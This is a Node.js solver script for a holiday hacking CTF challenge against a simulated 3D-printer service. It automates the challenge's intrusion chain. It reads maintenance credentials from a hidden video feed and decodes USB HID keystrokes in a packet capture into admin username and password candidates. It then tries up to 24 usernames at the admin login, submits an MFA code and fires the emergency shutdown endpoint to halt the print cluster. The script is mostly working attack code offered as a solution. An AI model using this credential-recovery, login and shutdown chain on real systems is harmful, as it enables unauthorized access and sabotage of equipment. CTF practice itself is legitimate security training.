'use strict';

const fs = require('node:fs');
const {createHash} = require('node:crypto');
const {collectCapture, decodeHidFieldCandidates, parseGcode} = require('./printer-forensics.cjs');

const PRINTER_ORIGIN = 'https://printer.2026.holidayhackchallenge.com';
const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));
const sha256 = value => createHash('sha256').update(value).digest('hex');

function loadVisualEvidence(file) {
  if (!file) throw Error('Visual evidence file is required');
  let parsed;
  try {
    parsed = JSON.parse(fs.readFileSync(file, 'utf8'));
  } catch (error) {
    throw Error('Visual evidence file is unreadable');
  }
  return validateVisualEvidence(parsed);
}

function validateVisualEvidence(value) {
  if (!value || typeof value !== 'object') throw Error('Invalid visual evidence');
  const maintenanceUsername = String(value.maintenanceUsername || '');
  const maintenancePassword = String(value.maintenancePassword || '');
  const mfaCode = String(value.mfaCode || '');
  const videoFrameSha256 = String(value.videoFrameSha256 || '');
  const renderedLayerSha256 = String(value.renderedLayerSha256 || '');
  const videoTime = Number(value.videoTime ?? 4.2);
  if (!/^[A-Za-z0-9_.-]{2,64}$/.test(maintenanceUsername)) throw Error('Invalid maintenance username reading');
  if (!/^[\x21-\x7e]{8,128}$/.test(maintenancePassword)) throw Error('Invalid maintenance password reading');
  if (!/^\d{3,6}-\d{3,6}$/.test(mfaCode)) throw Error('Invalid MFA reading');
  if (!/^[a-f0-9]{64}$/.test(videoFrameSha256)) throw Error('Invalid video frame hash');
  if (!/^[a-f0-9]{64}$/.test(renderedLayerSha256)) throw Error('Invalid rendered G-code hash');
  if (!Number.isFinite(videoTime) || videoTime < 0 || videoTime > 600) throw Error('Invalid video sample time');
  return {maintenanceUsername, maintenancePassword, mfaCode, videoFrameSha256, renderedLayerSha256, videoTime};
}

function parseDevicelist(value) {
  if (!value || !Array.isArray(value.devices) || value.devices.length > 64) throw Error('Device inventory was not returned');
  const devices = value.devices.filter(item => typeof item === 'string' && /^[A-Za-z0-9_-]{1,40}$/.test(item));
  if (devices.length !== value.devices.length) throw Error('Device inventory contains invalid entries');
  if (!devices.includes('MFA') || !devices.includes('Maintenance')) throw Error('Hidden Maintenance and MFA devices were not observed');
  return {deviceCount: devices.length, hiddenMaintenanceDevice: true};
}

function parseFeedMetadata(value) {
  if (!value || value.device !== 'Maintenance') throw Error('Maintenance feed metadata was not returned');
  const feed = String(value.feed || '');
  if (!/^\/static\/[A-Za-z0-9._-]{1,80}\.mp4$/.test(feed) || feed.includes('..')) throw Error('Unexpected Maintenance feed path');
  return feed;
}

function adminCredentialCandidates(fields) {
  if (!Array.isArray(fields) || fields.length !== 2 || !Array.isArray(fields[0]) || !Array.isArray(fields[1]))
    throw Error('Expected username and password HID fields');
  const usernames = [...new Set(fields[0].filter(item => typeof item === 'string' && /^[A-Za-z0-9_.-]{6,32}$/.test(item)))];
  const passwords = fields[1].filter(item => typeof item === 'string' && /^[\x21-\x7e]{8,128}$/.test(item));
  if (!usernames.length || usernames.length > 24 || passwords.length !== 1)
    throw Error('HID fields did not yield bounded administrator credentials');
  return {usernames, password: passwords[0], passwordCandidates: passwords.length};
}

async function findPrinterPage(game) {
  return game.context().pages().filter(page => {
    try { return new URL(page.url()).origin === PRINTER_ORIGIN; }
    catch { return false; }
  });
}

async function printerPage(game, {activateChallenge, timeoutMs = 15000} = {}) {
  let pages = await findPrinterPage(game);
  if (pages.length > 1) throw Error('Multiple HomeForge tabs are open');
  if (pages.length === 1) return {status: 'existing', page: pages[0]};
  if (typeof activateChallenge !== 'function') return {status: 'terminal-activation-unavailable'};
  const activation = await activateChallenge();
  if (!activation || activation.status !== 'terminal-clicked') return {status: 'terminal-activation-failed', activation};
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    pages = await findPrinterPage(game);
    if (pages.length > 1) throw Error('Multiple HomeForge tabs opened');
    if (pages.length === 1) {
      await pages[0].waitForLoadState('domcontentloaded', {timeout: timeoutMs}).catch(() => {});
      await pages[0].bringToFront().catch(() => {});
      return {status: 'opened', page: pages[0]};
    }
    await sleep(100);
  }
  return {status: 'printer-tab-unavailable'};
}

async function fetchJson(page, path) {
  const response = await page.evaluate(async target => {
    const result = await fetch(target, {credentials: 'include'});
    return {status: result.status, text: await result.text()};
  }, path);
  if (response.status !== 200) throw Error(`HomeForge API rejected ${path}`);
  try { return JSON.parse(response.text); }
  catch { throw Error(`HomeForge API did not return JSON from ${path}`); }
}

async function submitForm(page, path, fields) {
  return page.evaluate(async ({path, fields}) => {
    const response = await fetch(path, {
      method: 'POST',
      headers: {'Content-Type': 'application/x-www-form-urlencoded'},
      body: new URLSearchParams(fields),
      credentials: 'include',
      redirect: 'follow'
    });
    const text = await response.text();
    const documentView = new DOMParser().parseFromString(text, 'text/html');
    return {
      status: response.status,
      path: new URL(response.url).pathname,
      text: (documentView.body?.innerText || '').replace(/\s+/g, ' ').slice(0, 5000)
    };
  }, {path, fields});
}

async function captureVideoFrame(page, feedPath, videoTime) {
  return page.evaluate(async ({feedPath, videoTime}) => {
    const video = document.createElement('video');
    video.muted = true;
    video.preload = 'auto';
    video.src = feedPath;
    try {
      await new Promise((resolve, reject) => {
        video.onloadedmetadata = () => resolve();
        video.onerror = () => reject(new Error('Maintenance video failed to load'));
        setTimeout(() => reject(new Error('Maintenance video metadata timeout')), 10000);
      });
      if (!(video.videoWidth > 0 && video.videoHeight > 0)) throw Error('Maintenance video dimensions are unavailable');
      video.currentTime = videoTime;
      await new Promise((resolve, reject) => {
        const onSeeked = () => { video.removeEventListener('seeked', onSeeked); resolve(); };
        video.addEventListener('seeked', onSeeked);
        setTimeout(() => reject(new Error('Maintenance video seek timeout')), 10000);
      });
      const canvas = document.createElement('canvas');
      canvas.width = video.videoWidth;
      canvas.height = video.videoHeight;
      canvas.getContext('2d').drawImage(video, 0, 0);
      return {dataUrl: canvas.toDataURL('image/png'), width: canvas.width, height: canvas.height, duration: video.duration};
    } finally {
      video.removeAttribute('src');
      video.load();
    }
  }, {feedPath, videoTime});
}

async function renderGcodeLayer(page, segments, layer) {
  const lines = segments.filter(item => Math.abs(item.z - layer) < 0.001);
  if (lines.length < 100) throw Error('Expected a substantial extrusion layer');
  const rendered = await page.evaluate(lines => {
    const canvas = document.createElement('canvas');
    canvas.width = 1800;
    canvas.height = 500;
    const context = canvas.getContext('2d');
    const xs = lines.flatMap(item => [item.x1, item.x2]);
    const ys = lines.flatMap(item => [item.y1, item.y2]);
    const minX = Math.min(...xs), maxX = Math.max(...xs);
    const minY = Math.min(...ys), maxY = Math.max(...ys);
    const scale = Math.min(1700 / (maxX - minX), 400 / (maxY - minY));
    const offsetX = (canvas.width - (maxX - minX) * scale) / 2;
    const offsetY = (canvas.height - (maxY - minY) * scale) / 2;
    context.fillStyle = '#fff';
    context.fillRect(0, 0, canvas.width, canvas.height);
    context.strokeStyle = '#171717';
    context.lineWidth = 1.35;
    context.lineCap = 'round';
    for (const item of lines) {
      context.beginPath();
      context.moveTo(offsetX + (item.x1 - minX) * scale, canvas.height - offsetY - (item.y1 - minY) * scale);
      context.lineTo(offsetX + (item.x2 - minX) * scale, canvas.height - offsetY - (item.y2 - minY) * scale);
      context.stroke();
    }
    return {dataUrl: canvas.toDataURL('image/png'), scale, bounds: {minX, maxX, minY, maxY}};
  }, lines);
  return {...rendered, segments: lines.length};
}

async function solvePrinter(game, {activateChallenge, visualEvidence, record = async () => {}} = {}) {
  if (!visualEvidence) return {status: 'visual-evidence-required'};
  let evidence;
  try { evidence = validateVisualEvidence(visualEvidence); }
  catch (error) { return {status: 'visual-evidence-invalid', reason: String(error.message).slice(0, 160)}; }
  const opened = await printerPage(game, {activateChallenge});
  if (!opened.page) return opened;
  const page = opened.page;
  await page.bringToFront().catch(() => {});

  const deviceInventory = parseDevicelist(await fetchJson(page, '/api/devicelist'));
  const feed = parseFeedMetadata(await fetchJson(page, '/api/feed/Maintenance'));
  const frame = await captureVideoFrame(page, feed, evidence.videoTime);
  const frameBuffer = Buffer.from(String(frame.dataUrl).split(',')[1] || '', 'base64');
  const videoFrameSha256 = sha256(frameBuffer);
  if (videoFrameSha256 !== evidence.videoFrameSha256)
    return {status: 'visual-evidence-mismatch', stage: 'video', observedSha256: videoFrameSha256};
  await record('printer_live_video_reading', {hiddenMaintenanceDevice: deviceInventory.hiddenMaintenanceDevice, videoFrameSha256, videoDuration: frame.duration});

  const maintenance = await submitForm(page, '/maintenance', {
    username: evidence.maintenanceUsername,
    password: evidence.maintenancePassword
  });
  const maintenanceAuthenticationAccepted = maintenance.status === 200 && /Maintenance Center/i.test(maintenance.text) && /USB Diagnostic Capture/i.test(maintenance.text);
  if (!maintenanceAuthenticationAccepted)
    return {status: 'maintenance-login-unverified', maintenanceStatus: maintenance.status, maintenancePath: maintenance.path};

  const capture = await collectCapture(page);
  const pcapParsed = capture.packets > 1000 && capture.pcapBytes > 1000 && capture.hid.length >= 8 && capture.gcode.length >= 1000;
  if (!pcapParsed) return {status: 'capture-unverified', packetCount: capture.packets, hidReports: capture.hid.length};
  const fields = decodeHidFieldCandidates(capture.hid);
  const credentials = adminCredentialCandidates(fields);
  const segments = parseGcode(capture.gcode);
  if (segments.length < 100) return {status: 'gcode-unverified', extrusionSegments: segments.length};
  const layers = [...new Set(segments.map(item => item.z))].sort((a, b) => a - b);
  const renderLayer = layers[layers.length - 1];
  const gcodeSha256 = sha256(Buffer.from(capture.gcode, 'utf8'));
  const rendered = await renderGcodeLayer(page, segments, renderLayer);
  const renderBuffer = Buffer.from(String(rendered.dataUrl).split(',')[1] || '', 'base64');
  const renderSha256 = sha256(renderBuffer);
  if (renderSha256 !== evidence.renderedLayerSha256)
    return {status: 'visual-evidence-mismatch', stage: 'gcode', observedSha256: renderSha256};
  await record('printer_live_capture', {
    pcapParsed: true,
    packetCount: capture.packets,
    hidReports: capture.hid.length,
    usernameCandidates: credentials.usernames.length,
    passwordCandidates: credentials.passwordCandidates,
    extrusionSegments: segments.length,
    renderLayer,
    renderSha256
  });

  let login = null;
  let selectedUsername = null;
  for (const username of credentials.usernames.slice(0, 24)) {
    const attempt = await submitForm(page, '/admin', {username, password: credentials.password});
    if (attempt.status === 200 && attempt.path === '/admin/mfa' && /MFA Verification/i.test(attempt.text)) {
      login = attempt;
      selectedUsername = username;
      break;
    }
  }
  if (!selectedUsername || !login)
    return {status: 'admin-login-unverified', usernameCandidatesTried: credentials.usernames.length};

  const mfa = await submitForm(page, '/admin/mfa', {code: evidence.mfaCode});
  const mfaVerified = mfa.status === 200 && mfa.path === '/admin/dashboard' && /Administrative Control Center/i.test(mfa.text) && /EMERGENCY STOP/i.test(mfa.text);
  if (!mfaVerified) return {status: 'mfa-unverified', mfaStatus: mfa.status, mfaPath: mfa.path};

  const shutdown = await submitForm(page, '/admin/shutdown', {});
  const halted = /Emergency Stop Engaged/i.test(shutdown.text) && /CLUSTER HALTED/i.test(shutdown.text) && /All print operations have been terminated/i.test(shutdown.text);
  const actorNamed = /Shutdown authorized by [A-Za-z0-9_.-]{2,64}/i.test(shutdown.text);
  if (!(shutdown.status === 200 && halted && actorNamed))
    return {status: 'shutdown-unverified', shutdownStatus: shutdown.status, shutdownPath: shutdown.path, halted, actorNamed};

  await record('printer_live_shutdown', {
    maintenanceAuthenticationAccepted: true,
    adminLoginAdvancedToMfa: true,
    mfaAdvancedToDashboard: true,
    shutdownHalted: true,
    actorNamed: true
  });

  return {
    status: 'technical-complete',
    location: `${PRINTER_ORIGIN}/admin/shutdown`,
    discovery: {
      hiddenMaintenanceDevice: true,
      maintenanceVideoObserved: true,
      videoFrameSha256,
      videoDuration: frame.duration,
      feedPath: feed
    },
    forensics: {
      pcapParsed: true,
      hidDerived: true,
      gcodeRendered: true,
      zipBytes: capture.zipBytes,
      pcapBytes: capture.pcapBytes,
      packetCount: capture.packets,
      hidReports: capture.hid.length,
      usernameCandidates: credentials.usernames.length,
      passwordCandidates: credentials.passwordCandidates,
      selectedUsernameDerived: true,
      gcodeBytes: Buffer.byteLength(capture.gcode, 'utf8'),
      gcodeSha256,
      extrusionSegments: segments.length,
      renderLayer,
      renderSha256
    },
    stages: {maintenance: true, login: true, mfa: true, shutdown: true},
    serverChecks: {
      maintenanceAuthenticationAccepted: true,
      adminLoginAdvancedToMfa: true,
      mfaAdvancedToDashboard: true,
      shutdown: {path: '/admin/shutdown', httpStatus: shutdown.status, halted: true, actorNamed: true}
    }
  };
}

module.exports = {
  PRINTER_ORIGIN,
  loadVisualEvidence,
  validateVisualEvidence,
  parseDevicelist,
  parseFeedMetadata,
  adminCredentialCandidates,
  printerPage,
  submitForm,
  captureVideoFrame,
  renderGcodeLayer,
  solvePrinter
};
